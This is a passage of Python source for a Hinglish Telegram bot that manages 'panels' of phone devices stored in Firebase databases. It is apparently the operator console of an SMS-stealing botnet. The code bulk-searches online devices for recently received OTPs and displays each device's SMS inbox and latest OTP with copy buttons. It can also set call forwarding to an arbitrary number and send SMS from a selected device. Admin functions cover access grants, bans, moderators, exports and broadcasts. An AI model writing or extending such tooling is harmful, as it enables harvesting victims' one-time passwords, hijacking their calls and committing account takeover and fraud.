        tomorrow  = today + timedelta(days=1)

        matched_numbers = []
        for d, smss in zip(online_devices, sms_tasks):
            has_recent_otp = False
            latest_otp = None
            latest_date = None
            for sms in smss:
                body = sms.get("body") or sms.get("message") or sms.get("text") or ""
                otp = extract_otp(body)
                if otp and otp_in_date_range(sms):
                    has_recent_otp = True
                    latest_otp = otp
                    latest_date = sms_date(sms)
                    break
            if has_recent_otp:
                matched_numbers.append((d, latest_otp, latest_date))

        if not matched_numbers:
            result_text = (
                f"📡 <b>{original_tag}</b>\n"
                f"━━━━━━━━━━━━━━━━━━\n"
                f"🟢 Online check kiye: {len(online_devices)}\n"
                f"📅 Date range: {yesterday} → {tomorrow}\n"
                f"━━━━━━━━━━━━━━━━━━\n"
                f"❌ Kisi bhi online number pe aaj/kal/parson ka OTP nahi mila."
            )
            kb = InlineKeyboardMarkup([[InlineKeyboardButton("← BACK", callback_data="bulksearch_back"),
                                        InlineKeyboardButton("✕ CLOSE", callback_data="close_msg")]])
            await safe_edit(query, result_text, reply_markup=kb)
            return

        lines = [
            f"✅ <b>Bulk Search — {original_tag}</b>",
            f"━━━━━━━━━━━━━━━━━━",
            f"🟢 Online checked: {len(online_devices)}",
            f"🎯 OTP mila (aaj/kal/parson): {len(matched_numbers)}",
            f"📅 Range: {yesterday} / {today} / {tomorrow}",
            f"━━━━━━━━━━━━━━━━━━",
        ]
        num_only_lines = []
        for i, (d, otp, dt) in enumerate(matched_numbers, 1):
            num_str = d.numbers[0] if d.numbers else d.name
            lines.append(f"{i}. 🟢 {num_str}  🔑 {otp}  📅 {dt}")
            num_only_lines.append(num_str)
        lines.append("━━━━━━━━━━━━━━━━━━")
        lines.append("📋 <b>Sirf Numbers (copy karo):</b>")
        lines.append("\n".join(num_only_lines))

        full_text = "\n".join(lines)
        rows = []
        for d, otp, dt in matched_numbers[:20]:
            lbl = f"🟢 {d.numbers[0] if d.numbers else d.name}  🔑 {otp}"
            rows.append([InlineKeyboardButton(lbl, callback_data=f"sel:{d.id}")])
        rows.append([InlineKeyboardButton("← BACK", callback_data="bulksearch_back"),
                     InlineKeyboardButton("✕ CLOSE", callback_data="close_msg")])
        if len(full_text) > 4000:
            full_text = full_text[:3990] + "\n..."
        await safe_edit(query, full_text, reply_markup=InlineKeyboardMarkup(rows))
        return

    if data == "bulksearch_back" and is_admin:
        header = (f"🔍 <b>BULK SEARCH</b>\n"
                  f"━━━━━━━━━━━━━━━━━━\n"
                  f"Panel select karo — sirf online numbers jinka OTP\n"
                  f"aaj / kal / parson aaya ho, wahi milenge.\n"
                  f"━━━━━━━━━━━━━━━━━━")
        await safe_edit(query, header, reply_markup=bulksearch_panels_keyboard())
        return

    if data.startswith("panelref:"):
        safe_tag = data[9:]
        original_tag = find_tag_by_safe(safe_tag)
        if not original_tag:
            await safe_edit(query, "❌ Panel nahi mila.")
            return
        url = DATABASES.get(original_tag, "")
        if url:
            GLOBAL_DEVICE_CACHE[original_tag] = await fetch_db_data(original_tag, url)
        devices = await get_panel_devices(original_tag)
        text = panel_numbers_text(original_tag, devices)
        await safe_edit(query, text, reply_markup=panel_numbers_keyboard(original_tag, devices))
        return

    if data.startswith("sel:"):
        dev_id = data[4:]
        devices = await get_all_devices(is_admin)
        device = next((d for d in devices if d.id == dev_id), None)
        if not device: return
        if not is_admin and device.db_tag in ADMIN_ONLY_TAGS:
            await query.answer("🚫 Aapke paas is device ka access nahi hai!", show_alert=True)
            return

        # Focus this device so live OTP forward works while user is on terminal
        user_focus[chat_id] = dev_id
        back_page = user_page.get(chat_id, 0)

        latest_otp_line = ""
        try:
            recent = await get_device_sms(device, limit=SMS_LIMIT)
            for sms_item in recent:
                sms_key = sms_item.get("_key", "")
                if sms_key:
                    seen_ids.add(seen_key(dev_id, sms_key))

            if recent:
                body = recent[0].get("body") or recent[0].get("message") or recent[0].get("text") or ""
                otp = extract_otp(body)
                if otp:
                    latest_otp_line = f"\n🔑 Latest OTP: <code>{otp}</code>\n📅 {sms_date(recent[0])}"
                    # Log to OTP history
                    hist = user_otp_history.setdefault(chat_id, [])
                    hist.append({
                        "otp":   otp,
                        "num":   device_label(device),
                        "panel": device.db_tag,
                        "ts":    sms_date(recent[0]),
                    })
                    if len(hist) > OTP_HISTORY_MAX:
                        user_otp_history[chat_id] = hist[-OTP_HISTORY_MAX:]
        except Exception: pass

        nick = device_nicknames.get(dev_id, "")
        nick_line = f"\n🏷 Nickname: {nick}" if nick else ""
        text = (f"📱 DEVICE TERMINAL\n━━━━━━━━━━━━━━━━━━\n"
                f"Number: {device_label(device)}\nStatus: {device.status}\n"
                f"Server Node: {device.db_tag}{nick_line}{latest_otp_line}\n"
                f"━━━━━━━━━━━━━━━━━━\n"
                f"🔄 Refresh dabao naya OTP dekhne ke liye.")
        await safe_edit(query, text, reply_markup=device_action_keyboard(
            dev_id, back_page, user_id=chat_id, is_admin=is_admin))
        return

    if data.startswith("msgs:"):
        dev_id = data[5:]
        devices = await get_all_devices(is_admin)
        device = next((d for d in devices if d.id == dev_id), None)
        if not device: return
        if not is_admin and device.db_tag in ADMIN_ONLY_TAGS:
            await query.answer("🚫 Access nahi hai!", show_alert=True); return
        smss = await get_device_sms(device)
        if not smss:
            await safe_edit(query, "📭 No SMS found.",
                            reply_markup=InlineKeyboardMarkup([[InlineKeyboardButton("← BACK", callback_data=f"sel:{dev_id}")]]))
            return
        body_parts, otp_buttons = [], []
        for sms in smss:
            block, otp = format_sms_block(sms, device_label(device))
            body_parts.append(block)
            if otp: otp_buttons.append([InlineKeyboardButton(f"📋 Copy OTP: {otp}", callback_data=f"cp:{otp}")])
        otp_buttons.append([InlineKeyboardButton("🔙 Back to Terminal", callback_data=f"sel:{dev_id}")])
        full_text = "\n━━━━━━━━━━━━━━━━━━\n\n".join(body_parts)[:4000]
        await safe_edit(query, full_text, reply_markup=InlineKeyboardMarkup(otp_buttons))
        return

    if data.startswith("info:"):
        dev_id = data[5:]
        devices = await get_all_devices(is_admin)
        device = next((d for d in devices if d.id == dev_id), None)
        if not device: return
        if not is_admin and device.db_tag in ADMIN_ONLY_TAGS:
            await query.answer("🚫 Access nahi hai!", show_alert=True); return
        await query.message.reply_text(
            f"📱 Device Info:\n\n{device.device_info}\n🔋 Battery: {parse_battery(device.battery)}%\n📶 Network: {device.status}"
        )
        return

    if data.startswith("cf:"):
        pending_action[chat_id] = {"action": "execute_cf", "dev_id": data[3:]}
        await query.message.reply_text("📞 Forwarding number type karke send karein (e.g. `+919999911111`)")
        return

    if data.startswith("ss:"):
        pending_action[chat_id] = {"action": "execute_ss", "dev_id": data[3:]}
        await query.message.reply_text("💬 Format me send karein:\n`TARGET_NUMBER:MESSAGE_BODY`")
        return

    if data.startswith("cp:"):
        await query.answer(f"OTP: {data[3:]}", show_alert=True); return

    if data.startswith("kw_confirm:"):
        target_id = int(data[11:])
        if chat_id != target_id:
            await query.answer("Yeh aapka confirm nahi hai!", show_alert=True); return
        keyword = pending_kw_confirm.pop(chat_id, None)
        if not keyword:
            await query.answer("Session expire ho gaya. Dobara keyword daalo.", show_alert=True); return
        await query.answer("✅ Poora search shuru...")
        try: await query.message.delete()
        except: pass
        await _run_full_keyword_search(chat_id, keyword, is_admin, query.message.chat_id, ctx)
        return

    if data.startswith("kw_cancel:"):
        target_id = int(data[10:])
        if chat_id != target_id:
            await query.answer(); return
        pending_kw_confirm.pop(chat_id, None)
        await query.answer("❌ Search cancel ho gaya.", show_alert=True)
        try: await query.message.delete()
        except: pass
        return

    if data == "admin_refresh" and staff:
        await safe_edit(query, admin_panel_text(chat_id), reply_markup=admin_keyboard(chat_id)); return

    # ── FAVORITE PANELS ──────────────────────────────────
    if data.startswith("favtoggle:"):
        safe_tag = data[10:]
        original_tag = find_tag_by_safe(safe_tag)
        if not original_tag:
            await query.answer("Panel nahi mila", show_alert=True); return
        prefs = get_prefs(chat_id)
        favs = prefs.setdefault("fav_panels", [])
        if original_tag in favs:
            favs.remove(original_tag)
            await query.answer("☆ Unfavorited")
        else:
            favs.append(original_tag)
            await query.answer("⭐ Favorited")
        save_data()
        visible_tags = [t for t in DATABASES if is_admin or t not in ADMIN_ONLY_TAGS]
        total_panels = len(visible_tags)
        total_devs = sum(len(GLOBAL_DEVICE_CACHE.get(t, [])) for t in visible_tags)
        header = (f"🗂 <b>ALL PANELS</b>\n"
                  f"━━━━━━━━━━━━━━━━━━\n"
                  f"📡 Panels: {total_panels}  |  📱 Devices: {total_devs}\n"
                  f"⭐ Favorites updated\n"
                  f"━━━━━━━━━━━━━━━━━━")
        await safe_edit(
            query, header,
            reply_markup=panels_list_keyboard(is_admin=is_admin, user_id=chat_id),
        )
        return

    if data == "fav:manage":
        await safe_edit(
            query,
            "⭐ <b>Manage Favorites</b>\n━━━━━━━━━━━━━━━━━━\nStar pe tap → add/remove:",
            reply_markup=panels_list_keyboard(is_admin=is_admin, user_id=chat_id, manage_fav=True),
        )
        return

    # ── MANAGE MODS (super only) ─────────────────────────
    if data == "admin_mods" and is_admin:
        lines = [
            "🛡 <b>MODS</b>",
            "━━━━━━━━━━━━━━━━━━",
            f"Total mods: <b>{len(MOD_IDS)}</b>",
            "Mods can: grant / revoke / ban / user lists.",
            "Mods cannot: add panels, export, welcome, maintenance.",
            "━━━━━━━━━━━━━━━━━━",
        ]
        rows = []
        for mid in sorted(MOD_IDS):
            udata = all_users.get(mid, {})
            name = udata.get("name", "Unknown")
            lines.append(f"• {html_escape(name)} — <code>{mid}</code>")
            rows.append([InlineKeyboardButton(
                f"❌ Remove {name[:18]}", callback_data=f"modrm:{mid}"
            )])
        rows.append([InlineKeyboardButton("➕ ADD MOD", callback_data="mod_add")])
        rows.append([InlineKeyboardButton("← BACK", callback_data="admin_refresh")])
        await safe_edit(query, "\n".join(lines), reply_markup=InlineKeyboardMarkup(rows))
        return

    if data.startswith("modrm:") and is_admin:
        try:
            mid = int(data[6:])
        except ValueError:
            await query.answer("Bad ID", show_alert=True); return
        MOD_IDS.discard(mid)
        save_data()
        await query.answer("Mod removed", show_alert=True)
        # re-render
        lines = ["🛡 <b>MODS</b>", "━━━━━━━━━━━━━━━━━━", f"Total: <b>{len(MOD_IDS)}</b>"]
        rows = []
        for mid2 in sorted(MOD_IDS):
            udata = all_users.get(mid2, {})
            name = udata.get("name", "Unknown")
            lines.append(f"• {html_escape(name)} — <code>{mid2}</code>")
            rows.append([InlineKeyboardButton(f"❌ Remove {name[:18]}", callback_data=f"modrm:{mid2}")])
        rows.append([InlineKeyboardButton("➕ ADD MOD", callback_data="mod_add")])
        rows.append([InlineKeyboardButton("← BACK", callback_data="admin_refresh")])
        await safe_edit(query, "\n".join(lines), reply_markup=InlineKeyboardMarkup(rows))
        return

    if data == "mod_add" and is_admin:
        pending_action[chat_id] = {"action": "add_mod_pipe"}
        await query.message.reply_text(
            q("🛡 Naye mod ka <b>User ID</b> bhejein:"),
            parse_mode="HTML",
        )
        return

    if data == "admin_add_main_db" and is_admin:
        pending_action[chat_id] = {"action": "add_bulk_db"}
        await query.message.reply_text(
            "📝 Format:\n`TAG=https://your-url.firebaseio.com`\n\nEk sath max 20 URLs daal sakte hain.",
            parse_mode="Markdown"
        ); return

    if data == "admin_grant_access" and staff:
        pending_action[chat_id] = {"action": "grant_access_pipe"}
        await query.message.reply_text(
            "✅ Jis user ko access dena hai uska User ID bhejein:\n"
            "(User ID: /start karne par bot bata deta hai)",
            parse_mode="HTML"
        ); return

    if data == "admin_revoke_access" and staff:
        pending_action[chat_id] = {"action": "revoke_access_pipe"}
        await query.message.reply_text("❌ Jis user ka access hatana hai uska User ID bhejein:"); return

    if data == "admin_ban_user" and staff:
        pending_action[chat_id] = {"action": "ban_user_pipe"}
        await query.message.reply_text(
            q("🚫 Jis user ko ban karna hai uska <b>User ID</b> bhejein:"),
            parse_mode="HTML"
        )
        return

    if data == "admin_access_list" and staff:
        if not allowed_users:
            text = "🔐 <b>Access List</b>\n\nAbhi koi allowed user nahi hai."
        else:
            lines = ["🔐 <b>Allowed Users:</b>"]
            for uid in list(allowed_users)[:30]:
                udata = all_users.get(uid, {})
                name = udata.get("name", "Unknown")
                uname = udata.get("username", "")
                lines.append(f"• {name} (@{uname}) — <code>{uid}</code>")
            text = "\n".join(lines)
        await query.message.reply_text(text, parse_mode="HTML"); return

    if data == "admin_setadmin_list" and is_admin:
        await safe_edit(query, admin_setadmin_text(), reply_markup=admin_setadmin_keyboard(chat_id)); return

    if data.startswith("toggleadmin:") and is_admin:
        safe_tag = data[12:]
        original_tag = find_tag_by_safe(safe_tag)
        if not original_tag:
            await query.answer("❌ Panel nahi mila!", show_alert=True); return
        if original_tag in ADMIN_ONLY_TAGS:
            ADMIN_ONLY_TAGS.discard(original_tag)
            await query.answer(f"🔓 '{original_tag}' ab sab ko visible hai!", show_alert=True)
        else:
            ADMIN_ONLY_TAGS.add(original_tag)
            await query.answer(f"🔒 '{original_tag}' ab Admin-Only hai!", show_alert=True)
        save_data()
        await safe_edit(query, admin_setadmin_text(), reply_markup=admin_setadmin_keyboard(chat_id)); return

    if data == "admin_broadcast" and is_admin:
        pending_action[chat_id] = {"action": "broadcast_msg"}
        await query.message.reply_text(
            q(
                "📢 <b>BROADCAST</b>\n"
                "━━━━━━━━━━━━━━━━━━\n"
                "Ab woh message bhejein jo sabko jaana chahiye.\n\n"
                "✅ Premium emojis, quote format, custom fonts\n"
                "   sab exactly waise hi jayega jaise aap likhein.\n"
                "📌 Message <b>automatically pin</b> ho jayega\n"
                "   sabke chat mein.\n"
                "━━━━━━━━━━━━━━━━━━"
            ),
            parse_mode="HTML"
        )
        return

    if data == "admin_users" and staff:
        total = len(all_users)
        text = f"👥 <b>Total Users:</b> {total}\n\n"
        for count, (uid, udata) in enumerate(list(all_users.items())[:30], 1):
            access_icon = "✅" if has_access(uid) else "🚫"
            text += f"{count}. {access_icon} {udata.get('name','Unknown')} (<code>{uid}</code>)\n"
        await query.message.reply_text(text, parse_mode="HTML"); return

    # ── MAINTENANCE TOGGLE FROM ADMIN PANEL ──────────────
    if data == "admin_maintenance" and is_admin:
        global MAINTENANCE_MODE
        MAINTENANCE_MODE = not MAINTENANCE_MODE
        status = "🔴 ENABLED" if MAINTENANCE_MODE else "🟢 DISABLED"
        await query.answer(f"Maintenance {status}", show_alert=True)
        await safe_edit(query, admin_panel_text(chat_id), reply_markup=admin_keyboard(chat_id))
        if MAINTENANCE_MODE and _main_app:
            for uid in list(allowed_users):
                try:
                    await _main_app.bot.send_message(
                        uid,
                        q(f"🔧 <b>Bot Maintenance</b>\n\n{MAINTENANCE_MSG}"),
                        parse_mode="HTML"
                    )
                    await asyncio.sleep(0.05)
                except Exception:
                    pass
        return

    # ── EXPORT/IMPORT MENU FROM ADMIN PANEL ──────────────
    if data == "export:menu" and is_admin:
        kb = InlineKeyboardMarkup([
            [InlineKeyboardButton("📄 JSON",   callback_data="export:json"),
             InlineKeyboardButton("🗄 SQLite", callback_data="export:sqlite")],
            [InlineKeyboardButton("📊 CSV",    callback_data="export:csv"),
             InlineKeyboardButton("🍃 MongoDB Script", callback_data="export:mongo")],
            [InlineKeyboardButton("← BACK TO ADMIN", callback_data="admin_refresh"),
             InlineKeyboardButton("✕ CLOSE",  callback_data="close_msg")],
        ])
        await safe_edit(query,
            "📤 <b>EXPORT DATABASE</b>\n"
            "━━━━━━━━━━━━━━━━━━\n"
            "📄 JSON — Full state, re-importable\n"
            "🗄 SQLite — 3-table relational DB\n"
            "📊 CSV — Users + Databases files\n"
            "🍃 MongoDB — Python import script",
            reply_markup=kb
        )
        return

    if data == "import:menu" and is_admin:
        kb = InlineKeyboardMarkup([
            [InlineKeyboardButton("📄 JSON",    callback_data="import_fmt:json"),
             InlineKeyboardButton("🗄 SQLite",  callback_data="import_fmt:sqlite")],
            [InlineKeyboardButton("📊 CSV Users",   callback_data="import_fmt:csv_users"),
             InlineKeyboardButton("📊 CSV DBs",     callback_data="import_fmt:csv_dbs")],
            [InlineKeyboardButton("← BACK TO ADMIN", callback_data="admin_refresh"),
             InlineKeyboardButton("✕ CLOSE",   callback_data="close_msg")],
        ])
        await safe_edit(query,
            "📥 <b>IMPORT DATABASE</b>\n"
            "━━━━━━━━━━━━━━━━━━\n"
            "Format select karo, phir file bhejo.\n"
            "⚠️ Import MERGE karta hai — existing data safe.",
            reply_markup=kb
        )
        return

    # ── EXPORT CALLBACKS ─────────────────────────────────
    if data.startswith("export:") and is_admin:
        fmt = data[7:]
        await query.answer(f"⏳ Generating {fmt.upper()}...")
        try:
            if fmt == "json":
                await export_json(chat_id)
            elif fmt == "sqlite":
                await export_sqlite(chat_id)
            elif fmt == "csv":
                await export_csv(chat_id)
            elif fmt == "mongo":
                await export_mongo_uri(chat_id)
        except Exception as e:
            await query.message.reply_text(q(f"❌ Export error: {e}"), parse_mode="HTML")
        return

    # ── WELCOME MEDIA CALLBACKS ───────────────────────────
    if data.startswith("wm:") and is_admin:
        sub = data[3:]

        if sub == "menu":
            await safe_edit(query, _welcome_status_text(), reply_markup=_welcome_manage_kb())
            return

        if sub == "toggle":
            WELCOME_MEDIA["enabled"] = not WELCOME_MEDIA.get("enabled", True)
            save_data()
            status = "🟢 Enabled" if WELCOME_MEDIA["enabled"] else "🔴 Disabled"
            await query.answer(f"Welcome media {status}", show_alert=True)
            await safe_edit(query, _welcome_status_text(), reply_markup=_welcome_manage_kb())
            return

        if sub == "clear_media":
            WELCOME_MEDIA["type"]    = None
            WELCOME_MEDIA["file_id"] = None
            save_data()
            await query.answer("✅ Media cleared.", show_alert=True)
            await safe_edit(query, _welcome_status_text(), reply_markup=_welcome_manage_kb())
            return

        if sub == "reset":
            WELCOME_MEDIA.update({
                "enabled": True, "type": None, "file_id": None,
                "caption": (
                    "✨ <b>OTP PANEL</b> ✨\n"
                    "━━━━━━━━━━━━━━━━━━\n"
                    "Welcome, <b>{name}</b>! 👋\n\n"
                    "⚡ System online.\n"
                    "📡 All panels ready.\n"
                    "━━━━━━━━━━━━━━━━━━\n"
                    "Use the menu below to get started."
                ),
            })
            save_data()
            await query.answer("✅ Reset to defaults.", show_alert=True)
            await safe_edit(query, _welcome_status_text(), reply_markup=_welcome_manage_kb())
            return

        if sub == "set_media":
            pending_setwelcome[chat_id] = None   # None = default media (not per-user)
            await query.answer()
            await query.message.reply_text(
                q(
                    "🖼 <b>Send Welcome Media</b>\n"
                    "━━━━━━━━━━━━━━━━━━\n"
                    "Ab koi bhi bhejo:\n"
                    "• 🖼 Photo\n"
                    "• 🎬 Video\n"
                    "• 🎞 GIF / Animation\n"
                    "• 🎵 Audio\n"
                    "• 🎨 Sticker\n"
                    "• 📄 Document / File\n"
                    "━━━━━━━━━━━━━━━━━━\n"
                    "<i>Send /cancel to cancel.</i>"
                ),
                parse_mode="HTML"
            )
            return

        if sub == "edit_caption":
            pending_action[chat_id] = {"action": "wm_edit_caption"}
            await query.answer()
            await query.message.reply_text(
                q(
                    "✏️ <b>Edit Welcome Caption</b>\n"
                    "━━━━━━━━━━━━━━━━━━\n"
                    "Naya caption type karke bhejein.\n"
                    "HTML tags support hain: &lt;b&gt;, &lt;i&gt;, &lt;code&gt;\n"
                    "<i>Use {name} for user's first name.</i>\n"
                    "━━━━━━━━━━━━━━━━━━"
                ),
                parse_mode="HTML"
            )
            return

        if sub == "preview":
            await query.answer("⏳ Sending preview...")
            fake_user = type("U", (), {"first_name": "Preview User", "username": "preview", "id": chat_id})()
            try:
                await send_welcome_to(chat_id, fake_user, is_admin, ctx.bot,
                                      force_media=WELCOME_MEDIA)   # always preview default
            except Exception as e:
                await query.message.reply_text(q(f"❌ Preview error: {e}"), parse_mode="HTML")
            return

        # ── PER-USER OVERRIDE SUBCOMMANDs ─────────────────────
        if sub == "user_list":
            count = len(USER_WELCOME_MEDIA)
            header = (
                f"👤 <b>User Media Overrides</b>\n"
                f"━━━━━━━━━━━━━━━━━━\n"
                f"Total: <b>{count}</b> custom welcomes set\n"
                f"━━━━━━━━━━━━━━━━━━\n"
                f"User select karo → edit / preview / delete.\n"
                f"➕ ADD → new user ka ID daalo."
            )
            await safe_edit(query, header, reply_markup=_user_override_list_kb())
            return

        if sub == "user_add":
            pending_action[chat_id] = {"action": "wm_user_add_id"}
            await query.answer()
            await query.message.reply_text(
                q("👤 Jis user ka override set karna hai uska <b>User ID</b> bhejein:"),
                parse_mode="HTML"
            )
            return

        if sub.startswith("user_view:"):
            try: target_uid = int(sub.split(":")[1])
            except: await query.answer("❌ Bad ID."); return
            udata  = all_users.get(target_uid, {})
            name   = udata.get("name", f"User {target_uid}")
            media  = USER_WELCOME_MEDIA.get(target_uid, {})
            mtype  = media.get("type") or "Not set"
            has_m  = bool(media.get("file_id"))
            cap    = media.get("caption", "")
            text = (
                f"👤 <b>{name}</b> (<code>{target_uid}</code>)\n"
                f"━━━━━━━━━━━━━━━━━━\n"
                f"📎 Media type : <b>{mtype}</b>\n"
                f"{'✅' if has_m else '❌'} Media set  : <b>{'Yes' if has_m else 'No'}</b>\n"
                f"━━━━━━━━━━━━━━━━━━\n"
                f"📝 <b>Caption:</b>\n<i>{cap[:250] if cap else '(default caption)'}</i>"
            )
            await safe_edit(query, text, reply_markup=_user_override_view_kb(target_uid))
            return

        if sub.startswith("user_set_media:"):
            try: target_uid = int(sub.split(":")[1])
            except: await query.answer("❌ Bad ID."); return
            pending_setwelcome[chat_id] = target_uid
            await query.answer()
            udata = all_users.get(target_uid, {})
            name  = udata.get("name", f"User {target_uid}")
            await query.message.reply_text(
                q(
                    f"👤 <b>{name} ({target_uid})</b>\n"
                    f"━━━━━━━━━━━━━━━━━━\n"
                    f"Ab media bhejein (photo / video / GIF / sticker / audio / doc).\n"
                    f"<i>/cancel to cancel.</i>"
                ),
                parse_mode="HTML"
            )
            return

        if sub.startswith("user_edit_caption:"):
            try: target_uid = int(sub.split(":")[1])
            except: await query.answer("❌ Bad ID."); return
            pending_action[chat_id] = {"action": "wm_user_edit_caption", "target_uid": target_uid}
            await query.answer()
            await query.message.reply_text(
                q(
                    f"✏️ <b>Caption for User {target_uid}</b>\n"
                    f"━━━━━━━━━━━━━━━━━━\n"
                    f"Naya caption type karo.\n"
                    f"<i>{{name}} → user ka first name</i>\n"
                    f"Khali message bhejo → default caption use hoga."
                ),
                parse_mode="HTML"
            )
            return

        if sub.startswith("user_preview:"):
            try: target_uid = int(sub.split(":")[1])
            except: await query.answer("❌ Bad ID."); return
            await query.answer("⏳ Preview...")
            media = USER_WELCOME_MEDIA.get(target_uid, WELCOME_MEDIA)
            fake  = type("U", (), {"first_name": "Preview", "username": "preview", "id": target_uid})()
            try:
                await send_welcome_to(chat_id, fake, is_admin, ctx.bot, force_media=media)
            except Exception as e:
                await query.message.reply_text(q(f"❌ Preview error: {e}"), parse_mode="HTML")
            return

        if sub.startswith("user_delete:"):
            try: target_uid = int(sub.split(":")[1])
            except: await query.answer("❌ Bad ID."); return
            USER_WELCOME_MEDIA.pop(target_uid, None)
            save_data()
            await query.answer(f"✅ Override for {target_uid} deleted.", show_alert=True)
            count = len(USER_WELCOME_MEDIA)
            header = (
                f"👤 <b>User Media Overrides</b>\n"
                f"━━━━━━━━━━━━━━━━━━\n"
                f"Total: <b>{count}</b> custom welcomes set\n"
                f"━━━━━━━━━━━━━━━━━━"
            )
            await safe_edit(query, header, reply_markup=_user_override_list_kb())
            return

        return   # unknown wm sub

    # ── IMPORT FORMAT SELECTION ───────────────────────────
    if data.startswith("import_fmt:") and is_admin:
        fmt = data[11:]   # json | sqlite | csv_users | csv_dbs
        pending_import_format[chat_id] = fmt
        fmt_labels = {
            "json":      "📄 JSON file (.json)",
            "sqlite":    "🗄 SQLite file (.sqlite / .db)",
            "csv_users": "📊 CSV Users file",
            "csv_dbs":   "📊 CSV Databases file",
        }
        await query.message.reply_text(
            q(
                f"📥 <b>Import — {fmt_labels.get(fmt, fmt)}</b>\n"
                f"━━━━━━━━━━━━━━━━━━\n"
                f"Ab woh file bhejein.\n"
                f"⚠️ Data merge hoga, existing records safe rahenge."
            ),
            parse_mode="HTML"
        )
        return

    # ── COPY NUMBER ──────────────────────────────────────
    if data.startswith("copynum:"):
        dev_id = data[8:]
        devices = await get_all_devices(is_admin)
        device = next((d for d in devices if d.id == dev_id), None)
        if not device:
            await query.answer("Device nahi mila!", show_alert=True); return
        if device.numbers:
            nums_text = "\n".join(device.numbers)
            await query.answer(f"📋 {device.numbers[0]}", show_alert=True)
            await query.message.reply_text(
                f"📋 <b>Numbers (tap to copy):</b>\n"
                + "\n".join(f"<code>{n}</code>" for n in device.numbers),
                parse_mode="HTML"
            )
        else:
            await query.answer("Is device ka koi number nahi hai.", show_alert=True)
        return

    # ── PIN / UNPIN DEVICE ───────────────────────────────
    if data.startswith("pin:"):
        dev_id = data[4:]
        pins = user_pinned.setdefault(chat_id, set())
        if dev_id in pins:
            pins.discard(dev_id)
            await query.answer("📌 Unpinned!", show_alert=True)
        else:
            pins.add(dev_id)
            await query.answer("📌 Pinned! '📌 PINNED' menu mein dikhega.", show_alert=True)
        save_data()
        back_page = user_page.get(chat_id, 0)
        # Rebuild terminal text fresh so HTML edit doesn't break
        devices = await get_all_devices(is_admin)
        device  = next((d for d in devices if d.id == dev_id), None)
        if device:
            nick      = device_nicknames.get(dev_id, "")
            nick_line = f"\n🏷 Nickname: {nick}" if nick else ""
            term_text = (f"📱 DEVICE TERMINAL\n━━━━━━━━━━━━━━━━━━\n"
                         f"Number: {device_label(device)}\nStatus: {device.status}\n"
                         f"Server Node: {device.db_tag}{nick_line}\n"
                         f"━━━━━━━━━━━━━━━━━━\n"
                         f"🔄 Refresh dabao naya OTP dekhne ke liye.")
            await safe_edit(query, term_text, reply_markup=device_action_keyboard(
                dev_id, back_page, user_id=chat_id, is_admin=is_admin))
        else:
            await query.answer("Device nahi mila.", show_alert=True)
        return

    # ── SET NICKNAME (admin only) ─────────────────────────
    if data.startswith("setnick:") and is_admin:
        dev_id = data[8:]
        pending_action[chat_id] = {"action": "set_device_nick", "dev_id": dev_id}
        cur_nick = device_nicknames.get(dev_id, "")
        await query.answer()
        await query.message.reply_text(
            q(
                f"🏷 <b>Set Device Nickname</b>\n"
                f"━━━━━━━━━━━━━━━━━━\n"
                f"Device ID: <code>{dev_id[:12]}</code>\n"
                f"Current nick: <b>{cur_nick or 'None'}</b>\n\n"
                f"Naya nickname type karo.\n"
                f"Khali bhejo → nickname delete ho jayega."
            ),
            parse_mode="HTML"
        )
        return

    # ── ADMIN STATS ──────────────────────────────────────
    if data == "admin_stats" and is_admin:
        total_devs = sum(len(v) for v in GLOBAL_DEVICE_CACHE.values())
        total_online = sum(
            sum(1 for d in v if d.status == "online")
            for v in GLOBAL_DEVICE_CACHE.values()
        )
        total_nums = sum(
            sum(len(d.numbers) for d in v if d.numbers)
            for v in GLOBAL_DEVICE_CACHE.values()
        )
        total_history = sum(len(v) for v in user_otp_history.values())
        total_pinned  = sum(len(v) for v in user_pinned.values())
        text = (
            f"📊 <b>BOT STATS</b>\n"
            f"━━━━━━━━━━━━━━━━━━\n"
            f"👥 Total Users     : <code>{len(all_users)}</code>\n"
            f"✅ Allowed Users   : <code>{len(allowed_users)}</code>\n"
            f"🚫 Banned Users    : <code>{sum(1 for u in all_users.values() if u.get('banned'))}</code>\n"
            f"━━━━━━━━━━━━━━━━━━\n"
            f"📡 Panels          : <code>{len(DATABASES)}</code>\n"
            f"📱 Total Devices   : <code>{total_devs}</code>\n"
            f"🟢 Online Devices  : <code>{total_online}</code>\n"
            f"📞 Total Numbers   : <code>{total_nums}</code>\n"
            f"🔒 Admin-Only Tags : <code>{len(ADMIN_ONLY_TAGS)}</code>\n"
            f"━━━━━━━━━━━━━━━━━━\n"
            f"📌 Pinned (total)  : <code>{total_pinned}</code>\n"
            f"🕒 History entries : <code>{total_history}</code>\n"
            f"🏷 Nicknames set   : <code>{len(device_nicknames)}</code>\n"
            f"━━━━━━━━━━━━━━━━━━"
        )
        kb = InlineKeyboardMarkup([[InlineKeyboardButton("← BACK TO ADMIN", callback_data="admin_refresh")]])
        await safe_edit(query, text, reply_markup=kb)
        return

    # ── BAN LIST ─────────────────────────────────────────
    if data == "admin_ban_list" and staff:
        banned = [(uid, udata) for uid, udata in all_users.items() if udata.get("banned")]
        if not banned:
            text = "🚫 <b>Ban List</b>\n━━━━━━━━━━━━━━━━━━\nAbhi koi banned user nahi hai."
            kb = InlineKeyboardMarkup([[InlineKeyboardButton("← BACK", callback_data="admin_refresh")]])
            await safe_edit(query, text, reply_markup=kb)
            return
        rows = []
        lines = [f"🚫 <b>Banned Users ({len(banned)})</b>", "━━━━━━━━━━━━━━━━━━"]
        for uid, udata in banned[:20]:
            name = udata.get("name", "Unknown")
            lines.append(f"• {name} — <code>{uid}</code>")
            rows.append([InlineKeyboardButton(
                f"🔓 Unban: {name[:20]} ({uid})",
                callback_data=f"unban:{uid}"
            )])
        rows.append([InlineKeyboardButton("← BACK", callback_data="admin_refresh")])
        await safe_edit(query, "\n".join(lines), reply_markup=InlineKeyboardMarkup(rows))
        return

    # ── UNBAN ────────────────────────────────────────────
    if data.startswith("unban:") and staff:
        try:
            target_id = int(data[6:])
        except ValueError:
            await query.answer("Bad ID", show_alert=True); return
        if target_id in all_users:
            all_users[target_id]["banned"] = False
            save_data()
            name = all_users[target_id].get("name", str(target_id))
            await query.answer(f"✅ {name} unbanned!", show_alert=True)
            await log_event("BAN", f"🔓 Unbanned\n🆔 <code>{target_id}</code>\n🛡 Admin: <code>{chat_id}</code>")
        # Refresh ban list
        banned = [(uid, udata) for uid, udata in all_users.items() if udata.get("banned")]
        if not banned:
            text = "🚫 <b>Ban List</b>\n━━━━━━━━━━━━━━━━━━\nAbhi koi banned user nahi hai."
